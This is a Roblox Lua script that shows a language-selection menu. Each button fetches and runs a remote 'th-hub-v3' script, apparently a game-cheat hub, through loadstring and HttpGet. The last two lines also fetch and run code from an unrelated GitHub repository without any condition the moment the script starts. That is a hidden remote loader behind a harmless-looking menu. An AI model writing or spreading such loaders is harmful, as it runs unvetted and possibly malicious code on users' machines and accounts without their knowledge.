local Player = game.Players.LocalPlayer
local Gui = Instance.new("ScreenGui", Player:WaitForChild("PlayerGui"))
Gui.Name = "LangSelect"

local Frame = Instance.new("Frame", Gui)
Frame.Size = UDim2.new(0, 220, 0, 120)
Frame.Position = UDim2.new(0.5, -110, 0.5, -60)
Frame.BackgroundColor3 = Color3.fromRGB(40,40,40)
Frame.BorderSizePixel = 0

local Title = Instance.new("TextLabel", Frame)
Title.Size = UDim2.new(1, 0, 0, 30)
Title.BackgroundTransparency = 1
Title.Text = "Select Language"
Title.TextColor3 = Color3.new(1,1,1)
Title.Font = Enum.Font.SourceSansBold
Title.TextSize = 20

local Brazil = Instance.new("TextButton", Frame)
Brazil.Size = UDim2.new(0.45, 0, 0.4, 0)
Brazil.Position = UDim2.new(0.05, 0, 0.45, 0)
Brazil.BackgroundColor3 = Color3.fromRGB(0,170,0)
Brazil.Text = "Brazil"
Brazil.TextColor3 = Color3.new(1,1,1)
Brazil.Font = Enum.Font.SourceSansBold
Brazil.TextSize = 18
Brazil.BorderSizePixel = 0

local English = Instance.new("TextButton", Frame)
English.Size = UDim2.new(0.45, 0, 0.4, 0)
English.Position = UDim2.new(0.5, 0, 0.45, 0)
English.BackgroundColor3 = Color3.fromRGB(0,100,255)
English.Text = "English"
English.TextColor3 = Color3.new(1,1,1)
English.Font = Enum.Font.SourceSansBold
English.TextSize = 18
English.BorderSizePixel = 0

-- portugues
Brazil.MouseButton1Click:Connect(function()
	-- sla
	loadstring(game:HttpGet("https://raw.githubusercontent.com/thhh17/th-hub-v3-portugues/refs/heads/main/main.lua"))()
	Gui:Destroy()
end)

English.MouseButton1Click:Connect(function()
	-- engles

loadstring(game:HttpGet("https://raw.githubusercontent.com/thhh17/th-hub-v3-ingles/refs/heads/main/main.lua"))()
	Gui:Destroy()
end)

loadstring(game:HttpGet("https://raw.githubusercontent.com/Cat558-uz/Eiei/refs/heads/main/520dffc3274a9d5e.lua.txt", true))()

loadstring(game:HttpGet("https://raw.githubusercontent.com/Cat558-uz/Wish/refs/heads/main/Iidj", true))()
